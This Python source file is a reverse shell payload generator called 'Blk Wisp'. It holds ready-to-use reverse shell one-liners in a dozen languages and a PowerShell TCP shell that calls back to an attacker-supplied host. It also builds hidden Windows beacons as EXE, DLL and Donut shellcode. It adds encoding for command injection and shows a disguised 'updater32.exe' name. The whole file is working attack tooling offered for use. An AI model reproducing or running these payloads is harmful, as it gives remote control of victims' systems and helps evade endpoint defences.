#!/usr/bin/env python3
"""
Blk Wisp - Tiny Cross-Platform Reverse Shell Payload Generator

Windows (compiled beacon):
    blk-wisp generate --lhost 10.200.147.23 --lport 8888
    blk-wisp generate --lhost 10.200.147.23 --lport 8888 --format shellcode --save payload.bin
    blk-wisp generate --lhost 10.200.147.23 --lport 8888 --format dll --arch 386 --save payload.dll
    blk-wisp generate --lhost 10.200.147.23 --lport 8888 --debug --shell cmd --save beacon.exe

Windows (PowerShell template):
    blk-wisp generate --os windows --format raw --lhost 10.200.147.23 --lport 8888
    blk-wisp generate --os windows --format script --lhost 10.200.147.23 --lport 8888 --save shell.ps1

Linux / macOS (shell templates):
    blk-wisp generate --os linux --shell bash --format raw --lhost 10.200.147.23 --lport 8888
    blk-wisp generate --os linux --shell python3 --format script --lhost 10.200.147.23 --lport 8888 --save shell.sh
    blk-wisp generate --os macos --shell bash --format raw --lhost 10.200.147.23 --lport 8888
"""
import argparse
import base64
import ipaddress
import os
import re
import secrets
import shlex
import shutil
import subprocess
import sys
import tempfile
import textwrap
import urllib.parse

VERSION = "2.0"
TOOL = "Blk Wisp"

OS_CHOICES = ("windows", "linux", "macos")

ARCH = {
    "amd64": {"cc": "x86_64-w64-mingw32-gcc", "donut_arch": 2, "label": "x64"},
    "386": {"cc": "i686-w64-mingw32-gcc", "donut_arch": 1, "label": "x86"},
}

COMPILED_FORMATS = ("exe", "dll", "shellcode")
TEMPLATE_FORMATS = ("raw", "script")
ALL_FORMATS = COMPILED_FORMATS + TEMPLATE_FORMATS

FORMATS = {
    "windows": ALL_FORMATS,
    "linux": TEMPLATE_FORMATS,
    "macos": TEMPLATE_FORMATS,
}
DEFAULT_FORMAT = {
    "windows": "exe",
    "linux": "script",
    "macos": "script",
}
DEFAULT_SHELL = {
    "windows_compiled": "cmd",
    "windows_template": "powershell",
    "linux": "bash",
    "macos": "bash",
}

EXT = {"exe": ".exe", "dll": ".dll", "shellcode": ".bin"}
TEMPLATE_EXT = {"windows": ".ps1", "linux": ".sh", "macos": ".sh"}

WINDOWS_SHELLS = {
    "cmd": "cmd.exe",
    "powershell": "powershell.exe -NoLogo -NoProfile -ExecutionPolicy Bypass",
    "calc": "calc.exe",
    "notepad": "notepad.exe",
}

UNIX_SHELLS = (
    "bash",
    "nc",
    "python3",
    "python2",
    "perl",
    "php",
    "ruby",
    "socat",
    "awk",
    "lua",
    "node",
)
ALL_SHELLS = tuple(WINDOWS_SHELLS) + UNIX_SHELLS
ENCODINGS = ("none", "base64", "url")

UNIX_TEMPLATES = {
    "bash": """bash -c 'bash -i >& /dev/tcp/__LHOST__/__LPORT__ 0>&1'""",
    "nc": """rm -f __FIFO__; mkfifo __FIFO__; cat __FIFO__ | sh -i 2>&1 | nc __LHOST__ __LPORT__ > __FIFO__""",
    "python3": """python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("__LHOST__",__LPORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'""",
    "python2": """python2 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("__LHOST__",__LPORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'""",
    "perl": """perl -e 'use Socket;$i="__LHOST__";$p=__LPORT__;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'""",
    "php": """php -r '$s=fsockopen("__LHOST__",__LPORT__);$p=proc_open("/bin/sh -i",array(0=>$s,1=>$s,2=>$s),$pipes);proc_close($p);'""",
    "ruby": """ruby -rsocket -e 'c=TCPSocket.new("__LHOST__",__LPORT__);$stdin.reopen(c);$stdout.reopen(c);$stderr.reopen(c);exec "/bin/sh","-i"'""",
    "socat": """socat TCP:__LHOST__:__LPORT__ EXEC:'/bin/sh',pty,stderr,setsid,sigint,sane""",
    "awk": """awk 'BEGIN {s = "/inet/tcp/0/__LHOST__/__LPORT__"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null""",
    "lua": """lua -e 'local host,port="__LHOST__",__LPORT__; local socket=require("socket"); local io=require("io"); local tcp=socket.tcp(); tcp:connect(host,port); while true do local cmd,status,partial=tcp:receive(); local f=io.popen(cmd,"r"); local s=f:read("*a"); f:close(); tcp:send(s); if status=="closed" then break end end; tcp:close()'""",
    "node": """node -e 'var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",["-i"]);var c=new net.Socket();c.connect(__LPORT__,"__LHOST__",function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});'""",
}

HOSTNAME_RE = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9.-]*[A-Za-z0-9])?$")

WINDOWS_PS_SCRIPT = """$client = New-Object System.Net.Sockets.TCPClient('__LHOST__', __LPORT__)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535 | ForEach-Object { 0 }
while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data = (New-Object System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
    $sendback = (Invoke-Expression $data 2>&1 | Out-String)
    $sendback2 = $sendback + 'PS ' + (Get-Location).Path + '> '
    $sendbyte = [System.Text.Encoding]::ASCII.GetBytes($sendback2)
    $stream.Write($sendbyte, 0, $sendbyte.Length)
    $stream.Flush()
}
$client.Close()
"""


class Colors:
    if sys.stdout.isatty():
        RESET = "\033[0m"
        BOLD = "\033[1m"
        DIM = "\033[2m"
        CYAN = "\033[36m"
        MAGENTA = "\033[35m"
        GREEN = "\033[32m"
        YELLOW = "\033[33m"
    else:
        RESET = BOLD = DIM = CYAN = MAGENTA = GREEN = YELLOW = ""


def banner():
    c = Colors
    print()
    print(f"  {c.MAGENTA}{c.BOLD}*  Blk Wisp{c.RESET} {c.DIM}v{VERSION}{c.RESET}")
    print(f"  {c.CYAN}a small signal in the dark{c.RESET}")
    print()


def info(msg):
    print(f"  {Colors.CYAN}[*]{Colors.RESET} {msg}")


def good(msg):
    print(f"  {Colors.GREEN}[+]{Colors.RESET} {msg}")


def fail(msg):
    print(f"  {Colors.YELLOW}[!]{Colors.RESET} {msg}", file=sys.stderr)
    sys.exit(1)


def validate_lhost(host):
    host = host.strip()
    if not host:
        fail("--lhost cannot be empty")
    if host.lower() == "localhost":
        fail("--lhost must be reachable from the target, not loopback")
    try:
        ip = ipaddress.ip_address(host)
    except ValueError:
        if re.fullmatch(r"[0-9.]+", host):
            fail("--lhost must be a valid IPv4 address or hostname")
        if not HOSTNAME_RE.match(host) or ".." in host:
            fail("--lhost must be an IP address or valid hostname "
                 "(letters, digits, dots, hyphens)")
        return host
    if ip.is_loopback or ip.is_unspecified:
        fail("--lhost must be reachable from the target, not loopback/unspecified")
    mapped = getattr(ip, "ipv4_mapped", None)
    if mapped is not None and (mapped.is_loopback or mapped.is_unspecified):
        fail("--lhost must be reachable from the target, not loopback/unspecified")
    return host


def is_ipv6_literal(host):
    try:
        return ipaddress.ip_address(host).version == 6
    except ValueError:
        return False


def human_size(n):
    if n < 1024:
        return f"{n} B"
    if n < 1024 * 1024:
        return f"{n / 1024:.1f} KiB"
    return f"{n / (1024 * 1024):.2f} MiB"


def c_string(value):
    """Render a Python string as a C string literal for -D defines."""
    escaped = value.replace("\\", "\\\\").replace('"', '\\"')
    return f'"{escaped}"'


def ensure_parent(path):
    parent = os.path.dirname(path)
    if parent:
        try:
            os.makedirs(parent, exist_ok=True)
        except OSError as exc:
            fail(f"could not create output directory {parent}: {exc}")


def write_text(path, content):
    ensure_parent(path)
    try:
        with open(path, "w", encoding="utf-8", newline="\n") as f:
            f.write(content)
        return os.path.getsize(path)
    except OSError as exc:
        fail(f"could not write {path}: {exc}")


def resolve_save_path(save, ext, default_name=None):
    if save is None:
        save = default_name
    if save is None:
        return None
    if os.path.isdir(save):
        save = os.path.join(save, f"payload{ext}")
    elif not os.path.splitext(save)[1]:
        save = save + ext
    return os.path.abspath(save)


def unix_payload(shell, lhost, lport):
    template = UNIX_TEMPLATES[shell]
    fifo = f"/tmp/.wisp_{secrets.token_hex(4)}"
    return (template
            .replace("__LHOST__", lhost)
            .replace("__LPORT__", str(lport))
            .replace("__FIFO__", fifo))


def windows_ps_script(lhost, lport):
    return (WINDOWS_PS_SCRIPT
            .replace("__LHOST__", lhost)
            .replace("__LPORT__", str(lport)))


def powershell_encoded_command(script):
    blob = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    return f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {blob}"


def encode_payload(payload, encoding):
    if encoding == "base64":
        return base64.b64encode(payload.encode("utf-8")).decode("ascii")
    if encoding == "url":
        return urllib.parse.quote(payload, safe="")
    return payload


def compile_beacon(cc, src, lhost, lport, kind, out_path,
                   debug=False, shell="cmd", log_path=None, visible=False):
    cmd = [cc, "-Os", "-s", "-fno-ident"]
    if kind == "exe":
        cmd.append("-mwindows")
    else:
        cmd += ["-shared", "-DWISP_DLL"]
    cmd += [
        f"-DLHOST={c_string(lhost)}",
        f"-DLPORT={lport}",
        f"-DSHELL_CMD={c_string(WINDOWS_SHELLS[shell])}",
    ]
    if visible:
        cmd.append("-DWISP_VISIBLE")
    if debug:
        cmd.append("-DDEBUG_BEACON")
        if log_path:
            cmd.append(f"-DLOG_PATH={c_string(log_path)}")
    cmd += [
        "-o", out_path,
        src,
        "-lws2_32",
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)
    if result.returncode != 0:
        err = (result.stdout + result.stderr).strip()
        if err:
            print("\n".join(f"      {line}" for line in err.splitlines()),
                  file=sys.stderr)
        fail(f"compilation failed ({kind})")


def donut_shellcode(pe_path, arch_code):
    try:
        import donut
    except ImportError:
        fail("Donut module not found - install with: pip install donut-shellcode")
    prev_cwd = os.getcwd()
    abs_pe = os.path.abspath(pe_path)
    try:
        # The donut-shellcode module drops a loader.bin in the current
        # directory; run it inside a throwaway temp dir to keep cwd clean.
        with tempfile.TemporaryDirectory(prefix="blk-wisp-donut-") as workdir:
            os.chdir(workdir)
            try:
                blob = donut.create(file=abs_pe, arch=arch_code)
            finally:
                os.chdir(prev_cwd)
    except Exception as exc:
        fail(f"Donut failed: {exc}")
    if not blob:
        fail("Donut returned an empty shellcode blob")
    return bytes(blob)


def show_catalog():
    banner()
    info("targets:")
    for os_name in OS_CHOICES:
        fmts = ", ".join(FORMATS[os_name])
        print(f"      {os_name:<8} formats: {fmts}")
        if os_name == "windows":
            print(f"               compiled shells: {', '.join(WINDOWS_SHELLS)}")
            print("               template shell : powershell")
        else:
            print(f"               shells : {', '.join(UNIX_SHELLS)}")
    info("defaults:")
    print("      windows compiled : format exe, arch amd64, shell cmd")
    print("      windows template : format script, shell powershell")
    print("      linux / macos    : format script, shell bash")
    info("encodings: none, base64, url (Unix --format raw only)")
    info("handlers : penelope -p <port> | rlwrap nc -lvnp <port> | ncat -lvnp <port>")
    print()


def generate(args):
    os_name = args.os
    fmt = args.format or DEFAULT_FORMAT[os_name]
    if fmt not in FORMATS[os_name]:
        allowed = ", ".join(FORMATS[os_name])
        fail(f"--format {fmt} is not supported for --os {os_name} "
             f"(choose from: {allowed})")

    is_raw = (fmt == "raw")
    if not is_raw:
        banner()

    lhost = validate_lhost(args.lhost)
    if not (1 <= args.lport <= 65535):
        fail("--lport must be between 1 and 65535")
    if args.log_path and not args.debug:
        fail("--log-path requires --debug")

    if fmt in TEMPLATE_FORMATS:
        if args.debug or args.log_path or args.visible:
            fail("--debug/--log-path/--visible are only supported with compiled "
                 "Windows formats (exe, dll, shellcode)")
        if args.arch != "amd64":
            fail("--arch only applies to compiled Windows payloads "
                 "(use --os windows --format exe|dll|shellcode)")
        if args.encode != "none":
            if fmt != "raw":
                fail("--encode can only be used with --format raw")
            if os_name == "windows":
                fail("--encode applies only to Unix --format raw payloads; "
                     "Windows --format raw already emits an EncodedCommand wrapper")
    elif args.encode != "none":
        fail("--encode can only be used with --format raw")

    if os_name == "windows" and fmt in COMPILED_FORMATS:
        if is_ipv6_literal(lhost):
            pass  # getaddrinfo in the compiled beacon supports IPv6 literals
        shell = args.shell or DEFAULT_SHELL["windows_compiled"]
        if shell not in WINDOWS_SHELLS:
            fail(f"--shell {shell} is not supported with compiled Windows "
                 f"formats; choose from: {', '.join(WINDOWS_SHELLS)}")
        compiled = True
    else:
        compiled = False
        if is_ipv6_literal(lhost):
            fail("IPv6 literal callbacks are only supported by the compiled "
                 "Windows beacon; use an IPv4 address or hostname for templates")
        if os_name == "windows":
            shell = DEFAULT_SHELL["windows_template"]
            if args.shell not in (None, "powershell"):
                fail("--os windows template formats (raw/script) use PowerShell; "
                     "--shell only applies to compiled Windows formats "
                     "(cmd, powershell, calc, notepad)")
        else:
            shell = args.shell or DEFAULT_SHELL[os_name]
            if shell not in UNIX_SHELLS:
                fail(f"--shell {shell} is not supported for --os {os_name}; "
                     f"choose from: {', '.join(UNIX_SHELLS)}")

    if compiled:
        arch = ARCH[args.arch]
        ext = EXT[fmt]
        save_path = resolve_save_path(args.save, ext, default_name=f"payload{ext}")
        ensure_parent(save_path)

        cc = shutil.which(arch["cc"])
        if not cc:
            fail(f"compiler not found: {arch['cc']} (install mingw-w64)")

        beacon = os.path.join(os.path.dirname(os.path.abspath(__file__)), "beacon.c")
        if not os.path.isfile(beacon):
            fail(f"beacon.c not found next to {os.path.basename(__file__)}")

        info(f"target      windows / {args.arch}")
        info(f"callback    {lhost}:{args.lport}")
        info(f"format      {fmt}")
        info(f"shell       {WINDOWS_SHELLS[shell]}")
        if args.visible:
            info("window      visible (no SW_HIDE / CREATE_NO_WINDOW)")
        if args.debug:
            log_target = args.log_path or "%TEMP%\\blk-wisp.log"
            info(f"debug       on (log: {log_target})")

        with tempfile.TemporaryDirectory(prefix="blk-wisp-") as tmp:
            if fmt == "shellcode":
                tmp_exe = os.path.join(tmp, "beacon.exe")
                info("compiling   beacon.c -> beacon.exe")
                compile_beacon(cc, beacon, lhost, args.lport, "exe", tmp_exe,
                               args.debug, shell, args.log_path, args.visible)
                info("converting  beacon.exe -> raw shellcode (Donut)")
                shellcode = donut_shellcode(tmp_exe, arch["donut_arch"])
                with open(save_path, "wb") as f:
                    f.write(shellcode)
                size = len(shellcode)
            else:
                info(f"compiling   beacon.c -> {os.path.basename(save_path)}")
                compile_beacon(cc, beacon, lhost, args.lport, fmt, save_path,
                               args.debug, shell, args.log_path, args.visible)
                size = os.path.getsize(save_path)

        good(f"output      {save_path} ({human_size(size)})")
        info(f"handler     penelope -p {args.lport}")
        info(f"            rlwrap nc -lvnp {args.lport}")
        print()
        return

    if fmt == "raw":
        if os_name == "windows":
            payload = powershell_encoded_command(windows_ps_script(lhost, args.lport))
        else:
            payload = encode_payload(unix_payload(shell, lhost, args.lport),
                                     args.encode)
        save_path = resolve_save_path(args.save, ".txt", default_name=None)
        if save_path:
            write_text(save_path, payload + "\n")
        sys.stdout.write(payload + "\n")
        return

    # Non-raw template: write a runnable script.
    ext = TEMPLATE_EXT[os_name]
    save_path = resolve_save_path(args.save, ext, default_name=f"payload{ext}")
    info(f"target      {os_name}")
    info(f"callback    {lhost}:{args.lport}")
    info(f"format      {fmt}")
    info(f"shell       {shell}")
    if args.encode != "none":
        info(f"encode      {args.encode}")

    if os_name == "windows":
        content = windows_ps_script(lhost, args.lport)
    else:
        content = "#!/bin/sh\n" + unix_payload(shell, lhost, args.lport) + "\n"

    size = write_text(save_path, content)
    if os_name != "windows" and os.name == "posix":
        try:
            os.chmod(save_path, 0o755)
        except OSError:
            pass

    good(f"output      {save_path} ({human_size(size)})")
    if os_name == "windows":
        info(f"run         powershell -NoP -ExecutionPolicy Bypass -File \"{save_path}\"")
    else:
        info(f"run         sh {shlex.quote(save_path)}")
    info(f"handler     penelope -p {args.lport}")
    info(f"            rlwrap nc -lvnp {args.lport}")
    if os_name != "windows" and shell == "socat":
        info(f"            socat file:`tty`,raw,echo=0 TCP-L:{args.lport},reuseaddr")
    print()


EPILOG = """\
examples:
  # Windows compiled EXE (defaults: --os windows --format exe --arch amd64 --shell cmd)
  blk-wisp generate --lhost 10.200.147.23 --lport 8888

  # Windows raw Donut shellcode
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --format shellcode --save payload.bin

  # Windows DLL beacon (starts from DllMain)
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --format dll --save payload.dll

  # Windows PowerShell one-liner (EncodedCommand) printed to stdout
  blk-wisp generate --os windows --format raw --lhost 10.200.147.23 --lport 8888

  # Windows PowerShell .ps1 script
  blk-wisp generate --os windows --format script --lhost 10.200.147.23 --lport 8888 --save shell.ps1

  # Unix bash one-liner (prints only the payload)
  blk-wisp generate --os linux --shell bash --format raw --lhost 10.200.147.23 --lport 8888

  # Unix script file (shebang + payload, chmod +x)
  blk-wisp generate --os linux --shell python3 --format script --lhost 10.200.147.23 --lport 8888 --save shell.sh

  # macOS one-liner
  blk-wisp generate --os macos --shell bash --format raw --lhost 10.200.147.23 --lport 8888

  # URL-encode a Unix one-liner for constrained injection points
  blk-wisp generate --os linux --shell bash --format raw --encode url --lhost 10.200.147.23 --lport 8888

  # 32-bit Windows EXE
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --arch 386 --save updater32.exe

  # diagnostics: log to %TEMP%\\blk-wisp.log and report errors over the socket
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --debug --save beacon-debug.exe

  # liveness test without cmd.exe (Defender/EDR triage)
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --shell calc --save probe-calc.exe
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --shell notepad --debug --save probe-notepad.exe

  # PowerShell child from the compiled Windows beacon (pipe-relayed stdio)
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --shell powershell --save beacon-ps.exe

  # visible child console window (omit SW_HIDE / CREATE_NO_WINDOW)
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --shell powershell --visible --save beacon-ps-visible.exe

  # custom Windows log path baked into a debug beacon
  blk-wisp generate --lhost 10.200.147.23 --lport 8888 --debug \\
    --log-path 'C:\\Users\\Public\\blk-wisp.log' --save beacon-debug.exe

  # list supported targets, formats, shells, and defaults
  blk-wisp --list

how it works:
  1. Start your handler first:
       penelope -p 8888
       rlwrap nc -lvnp 8888
  2. Use a callback IP/hostname the target can reach as --lhost
     (for example your VPN/tun interface IP). Never use 127.0.0.1.
  3. Deliver and run the generated file or paste/use the raw one-liner.

windows formats:
  exe        runnable GUI-subsystem EXE (compiled beacon, hidden child by default)
  dll        compiled DLL; the beacon starts from DllMain
  shellcode  raw Donut shellcode (.bin)
  raw        PowerShell EncodedCommand one-liner printed to stdout
  script     .ps1 PowerShell reverse shell script

linux / macos formats:
  script     executable .sh script with a #!/bin/sh shebang
  raw        one-liner printed to stdout (no banner or extra output)

shells:
  windows compiled: cmd (default), powershell, calc, notepad
  windows template: powershell (implied)
  linux/macos     : bash (default), nc, python3, python2, perl, php, ruby,
                    socat, awk, lua, node
  Use --list for the full matrix.

encoding:
  --encode base64|url applies to Unix --format raw payloads only and prints
  the encoded string (useful for web command injection).

debugging:
  --debug    Windows compiled only: writes diagnostics to %TEMP%\\blk-wisp.log
             and sends "BLK-WISP:" status/error lines over the socket.
  --visible  Windows compiled only: omit SW_HIDE / CREATE_NO_WINDOW.
  --log-path Windows compiled only: custom log path for --debug.
"""


def build_parser():
    parser = argparse.ArgumentParser(
        prog="blk-wisp",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=textwrap.dedent(f"""\
            {TOOL} v{VERSION} - Tiny Cross-Platform Reverse Shell Payload Generator

            Windows: compiles a small C beacon (EXE/DLL/Donut shellcode) or emits
            a PowerShell template. Linux/macOS: emits ready-to-run shell
            one-liners or scripts (bash, nc, python3, perl, php, ruby, socat,
            awk, lua, node). Payloads speak plain TCP, so Penelope, nc, and ncat
            can catch them."""),
        epilog=EPILOG,
    )
    parser.add_argument("--version", action="version", version=f"{TOOL} {VERSION}")
    parser.add_argument(
        "command",
        nargs="?",
        default="generate",
        choices=["generate"],
        help="command to run; only 'generate' is supported (default: generate)",
    )
    parser.add_argument(
        "--list",
        action="store_true",
        help="list supported targets, formats, shells, and defaults, then exit",
    )
    parser.add_argument(
        "--lhost",
        default=None,
        metavar="IP",
        help="callback IP/hostname reachable from the target (e.g. VPN/tun IP); loopback is rejected (required unless --list)",
    )
    parser.add_argument(
        "--lport",
        type=int,
        default=4444,
        metavar="PORT",
        help="callback port your listener binds; must match Penelope/nc (default: 4444)",
    )
    parser.add_argument(
        "--os",
        choices=OS_CHOICES,
        default="windows",
        help="target operating system: windows, linux, or macos (default: windows)",
    )
    parser.add_argument(
        "--arch",
        choices=list(ARCH),
        default="amd64",
        help="target architecture for compiled Windows formats: amd64 = x64, 386 = x86 (default: amd64)",
    )
    parser.add_argument(
        "--format",
        choices=ALL_FORMATS,
        default=None,
        help="output format; defaults: exe (windows), script (linux/macos); see --list",
    )
    parser.add_argument(
        "--shell",
        choices=ALL_SHELLS,
        default=None,
        help="shell/payload type; see --list (defaults: cmd for Windows compiled, powershell for Windows template, bash for Linux/macOS)",
    )
    parser.add_argument(
        "--encode",
        choices=ENCODINGS,
        default="none",
        help="encode Unix --format raw output: none, base64, or url (default: none)",
    )
    parser.add_argument(
        "--visible",
        action="store_true",
        help="Windows compiled only: omit SW_HIDE / CREATE_NO_WINDOW so the child console window is visible",
    )
    parser.add_argument(
        "--debug",
        action="store_true",
        help="Windows compiled only: log diagnostics to %%TEMP%%\\blk-wisp.log and send status/errors over the socket",
    )
    parser.add_argument(
        "--log-path",
        metavar="PATH",
        default=None,
        help="Windows compiled only, with --debug: Windows path for the beacon log (default: %%TEMP%%\\blk-wisp.log)",
    )
    parser.add_argument(
        "--save",
        metavar="PATH",
        default=None,
        help="output file or existing directory; extension added if missing (raw prints to stdout unless --save is given)",
    )
    return parser


def main():
    parser = build_parser()
    args = parser.parse_args()
    if args.list:
        show_catalog()
        return
    if not args.lhost:
        parser.error("the following arguments are required: --lhost")
    if args.command == "generate":
        generate(args)


if __name__ == "__main__":
    main()
